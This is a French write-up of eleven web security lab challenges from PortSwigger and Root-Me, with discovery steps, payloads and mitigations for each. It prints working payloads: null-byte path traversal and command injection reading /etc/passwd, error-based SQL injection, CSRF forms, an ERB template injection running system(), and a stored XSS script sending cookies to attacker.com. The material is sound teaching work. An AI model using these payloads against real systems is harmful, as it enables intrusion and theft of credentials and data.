# Documentation des Challenges de Sécurité Web

Ce document regroupe les solutions détaillées pour les challenges demandés dans le cadre du projet de sécurité.

## Sommaire
1. [File path traversal - null byte bypass](#1-file-path-traversal---null-byte-bypass)
2. [PHP - Filters](#2-php---filters)
3. [CSRF - Contournement de jeton](#3-csrf---contournement-de-jeton)
4. [CSRF - Token not tied to user session](#4-csrf---token-not-tied-to-user-session)
5. [CSRF - Referer validation depends on header presence](#5-csrf---referer-validation-depends-on-header-presence)
6. [JWT - Jeton révoqué](#6-jwt---jeton-révoqué)
7. [SQL injection - Error](#7-sql-injection---error)
8. [Injection de commande - Contournement de filtre](#8-injection-de-commande---contournement-de-filtre)
9. [XSS - Stockée 2](#9-xss---stockée-2)
10. [SSTI - Unknown language with documented exploit](#10-ssti---unknown-language-with-documented-exploit)
11. [API - Mass Assignment](#11-api---mass-assignment)

---

## 1. File path traversal - null byte bypass
**URL**: [PortSwigger Lab](https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass)

### Étapes de découverte
1. Observation des requêtes de chargement d'images : l'application utilise un paramètre `filename` (ex: `filename=image.jpg`).
2. Test d'une traversée de répertoire classique : `../../../etc/passwd`. L'application renvoie une erreur indiquant que le fichier doit se terminer par une extension autorisée (.jpg, .png).
3. Tentative de contournement de l'extension : En ajoutant une extension après le fichier cible (`../../../etc/passwd.jpg`), le fichier n'est pas trouvé car il n'existe pas sous ce nom exact.

### Payload utilisé
Le payload utilise un octet nul (`%00`) pour tromper la validation de l'extension tout en arrêtant la lecture du chemin au niveau du système de fichiers.
**Payload** : `../../../etc/passwd%00.jpg`

*Note : Le système de fichiers (en C/PHP) s'arrêtera au caractère nul, ouvrant `/etc/passwd`, tandis que la validation de l'application verra bien le suffixe `.jpg`.*

### Recommandations
- Valider strictement les entrées utilisateur contre une liste blanche.
- Utiliser des fonctions comme `basename()` pour ne garder que le nom du fichier.
- Configurer les permissions du système de fichiers pour limiter l'accès de l'application.
- **Référence** : [OWASP File Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)

---

## 2. PHP - Filters
**URL**: [Root-Me PHP Filters](https://www.root-me.org/fr/Challenges/Web-Serveur/PHP-Filters)

### Étapes de découverte
1. L'application permet d'inclure des fichiers via un paramètre (ex: `page=index`).
2. En essayant d'inclure des fichiers PHP, le code est exécuté et non affiché.
3. L'objectif est de lire le code source de `config.php` pour trouver des identifiants ou le flag.

### Payload utilisé
L'utilisation du wrapper `php://filter` permet d'encoder le contenu en Base64 avant qu'il ne soit traité/affiché, évitant ainsi son exécution par l'interpréteur PHP.
**Payload** : `php://filter/read=convert.base64-encode/resource=index.php`

### Recommandations
- Désactiver `allow_url_include` dans la configuration PHP.
- Utiliser une liste blanche pour les fichiers pouvant être inclus.
- **Référence** : [PHP Wrappers Documentation](https://www.php.net/manual/fr/wrappers.php.php)

---

## 3. CSRF - Contournement de jeton
**URL**: [Root-Me CSRF - Jeton](https://www.root-me.org/fr/Challenges/Web-Client/CSRF-contournement-de-jeton)

### Étapes de découverte
1. Analyse de la requête de changement de mot de passe : elle contient un jeton anti-CSRF.
2. Si on supprime le paramètre du jeton dans la requête, l'application rejette l'action.
3. Cependant, en changeant la méthode de la requête de `POST` à `GET`, le serveur vérifie-t-il toujours le jeton ?

### Payload utilisé
Changer la méthode en `GET` et passer les paramètres de changement de mot de passe sans le jeton.
**Payload** : `GET /profile/change_password?new_password=hacked&confirm_password=hacked`

### Recommandations
- Forcer l'utilisation de méthodes sécurisées (POST/PUT) pour les actions sensibles.
- S'assurer que le jeton anti-CSRF est vérifié pour TOUTES les méthodes de requête.
- **Référence** : [OWASP CSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

---

## 4. CSRF - Token not tied to user session
**URL**: [PortSwigger CSRF - Non lié à la session](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session)

### Étapes de découverte
1. L'application utilise des jetons anti-CSRF classiques.
2. Une analyse plus fine montre que le serveur vérifie la validité du jeton, mais ne vérifie pas s'il appartient à l'utilisateur qui fait la requête.
3. On peut utiliser un jeton valide obtenu depuis son propre compte pour forger une requête pour une autre victime.

### Payload utilisé
Obtenir un jeton CSRF valide via sa propre session, puis forger l'URL ou le formulaire pour la victime en insérant ce jeton.
**Payload** : `<form action="https://vulnerable-site.com/email/change" method="POST"> <input type="hidden" name="email" value="hacker@attacker.com"> <input type="hidden" name="csrf" value="VALID_ATTACKER_TOKEN"> </form>`

### Recommandations
- Lier le jeton anti-CSRF à l'identifiant de session de l'utilisateur de manière cryptographique.
- Utiliser des mécanismes comme les cookies SameSite (Lax ou Strict).
- **Référence** : [PortSwigger CSRF Guide](https://portswigger.net/web-security/csrf)

---

## 5. CSRF - Referer validation depends on header presence
**URL**: [PortSwigger Referer Bypass](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-dependson-header-being-present)

### Étapes de découverte
1. L'application bloque les requêtes dont le header `Referer` provient d'un domaine tiers.
2. On remarque que si le header `Referer` est totalement absent, la validation est ignorée.
3. Le but est de forger une requête CSRF sans que le navigateur n'envoie de header `Referer`.

### Payload utilisé
L'utilisation de la balise meta `referrer` configurée sur `never` ou `no-referrer` permet d'omettre ce header.
**Payload** : `<meta name="referrer" content="no-referrer"> <form action="..." ...> ... </form>`

### Recommandations
- Ne jamais faire confiance à l'absence d'un en-tête pour valider la sécurité.
- Utiliser des jetons anti-CSRF comme mesure principale de défense.
- **Référence** : [Bypassing Referer Checks](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses)

---

## 6. JWT - Jeton révoqué
**URL**: [Root-Me JWT - Révoqué](https://www.root-me.org/fr/Challenges/Web-Serveur/JWT-Jeton-revoque)

### Étapes de découverte
1. L'application utilise des JSON Web Tokens (JWT) pour l'authentification.
2. On intercepte un token dont la validité est normalement terminée ou révoquée.
3. On teste si le serveur vérifie réellement la liste de révocation ou s'il se contente de vérifier la signature (qui est toujours mathématiquement valide).

### Payload utilisé
Réutilisation d'un token volé ou précédemment révoqué pour accéder à une ressource protégée. Souvent, la faille consiste à utiliser un secret faible ou une absence de vérification de l'état du token.
**Analyse** : Le serveur ne maintient pas d'état sur les tokens révoqués (Blacklist) ou la clé de signature a été compromise.

### Recommandations
- Implémenter une liste noire (blacklist) des tokens révoqués jusqu'à leur expiration.
- Utiliser des secrets forts ou des clés asymétriques (RS256).
- **Référence** : [JWT Security Best Practices](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)

---

## 7. SQL injection - Error
**URL**: [Root-Me SQLi - Error](https://www.root-me.org/fr/Challenges/Web-Serveur/SQL-injection-Error)

### Étapes de découverte
1. Injection de caractères spéciaux (`'`) provoquant une erreur SQL visible dans la réponse HTTP.
2. L'application affiche les erreurs générées par le moteur de base de données.
3. On peut utiliser ces erreurs pour extraire des informations sensibles.

### Payload utilisé
Utilisation de fonctions causant des erreurs formatées (ex: `extractvalue`, `updatexml` sous MySQL).
**Payload** : `1' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT(0x7e, (SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1), 0x7e) AS x FROM information_schema.tables GROUP BY x) AS y) -- `

### Recommandations
- Utiliser des requêtes préparées (Prepared Statements).
- Désactiver l'affichage des erreurs SQL détaillées en production.
- **Référence** : [SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

---

## 8. Injection de commande - Contournement de filtre
**URL**: [Root-Me Command Injection](https://www.root-me.org/fr/Challenges/Web-Serveur/Injection-de-commande-Contournement-de-filtre)

### Étapes de découverte
1. L'application prend une entrée (ex: une IP pour un ping) et l'exécute dans un shell.
2. Les caractères classiques `;` ou `&&` sont filtrés par l'application.
3. On doit trouver d'autres opérateurs de commande ou des caractères d'échappement.

### Payload utilisé
Utilisation d'opérateurs de redirection ou de caractères alternatifs comme le `|` (pipe) ou le retour chariot (`\n`).
**Payload** : `127.0.0.1%0acat /etc/passwd` ou `127.0.0.1 | cat /etc/passwd`

### Recommandations
- Éviter d'utiliser des fonctions d'exécution système (os.system, exec, shell_exec).
- Utiliser des APIs spécialisées (ex: librairies de ping natives au langage).
- Filtrer strictement les entrées avec des expressions régulières définies sur le format attendu.
- **Référence** : [OWASP OS Command Injection](https://owasp.org/www-community/attacks/Command_Injection)

---

## 9. XSS - Stockée 2
**URL**: [Root-Me XSS Stockée](https://www.root-me.org/fr/Challenges/Web-Client/XSS-Stockee-2)

### Étapes de découverte
1. Un formulaire (type commentaire ou profil) permet de soumettre du texte stocké en base de données.
2. L'entrée est affichée sans échappement adéquat sur une autre page visitée par d'autres utilisateurs (ou un administrateur).
3. On cherche à exfiltrer les cookies de l'utilisateur qui verra notre payload.

### Payload utilisé
Un script qui envoie le `document.cookie` vers un serveur contrôlé par l'attaquant.
**Payload** : `<script>fetch('http://attacker.com/steal?cookie=' + btoa(document.cookie));</script>`

### Recommandations
- Toujours échapper les données dynamiques lors de l'affichage (Context-aware output encoding).
- Utiliser une Content Security Policy (CSP).
- Marquer les cookies sensibles comme `HttpOnly`.
- **Référence** : [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Scripting_Prevention_Cheat_Sheet.html)

---

## 10. SSTI - Unknown language with documented exploit
**URL**: [PortSwigger SSTI](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit)

### Étapes de découverte
1. Identification d'une injection de template (SSTI) dans un champ de message ou de profil.
2. Test des empreintes (`{{7*7}}`). Si `49` est affiché, l'injection est confirmée.
3. Identification du moteur de template (ex: Jinja2/Mako/Ruby ERB). Ici, le but est de trouver le moteur spécifique et d'utiliser un exploit documenté.

### Payload utilisé
Souvent pour un moteur comme ERB (Ruby) :
**Payload** : `<%= system('cat /etc/passwd') %>` ou `<%= File.read('/etc/passwd') %>`

### Recommandations
- Utiliser des environnements de template "sandboxés".
- Ne jamais autoriser l'utilisateur à modifier directement le contenu des fichiers de template.
- Préférer les moteurs de template modernes qui échappent par défaut.
- **Référence** : [PortSwigger SSTI Guide](https://portswigger.net/web-security/server-side-template-injection)

---

## 11. API - Mass Assignment
**URL**: [Root-Me API Mass Assignment](https://www.root-me.org/fr/Challenges/Web-Serveur/API-Mass-Assignment)

### Étapes de découverte
1. L'application permet de mettre à jour son profil utilisateur via une requête JSON (API rest).
2. L'application mappe directement l'objet JSON reçu sur l'objet utilisateur en base de données sans filtrer les champs sensibles.
3. On teste l'ajout de champs non présents dans le formulaire UI, comme `role` ou `is_admin`.

### Payload utilisé
Ajout d'un paramètre sensible dans le JSON de la requête `PUT` ou `PATCH`.
**Payload** : `{"username": "testuser", "email": "test@test.com", "is_admin": true}`

### Recommandations
- Utiliser des objets de transfert de données (DTO) pour limiter les champs modifiables.
- Définir explicitement les champs autorisés à la mise à jour (Allowlisting).
- **Référence** : [OWASP API Security - Mass Assignment](https://owasp.org/www-project-api-security/2019/en/src/api6-mass-assignment)
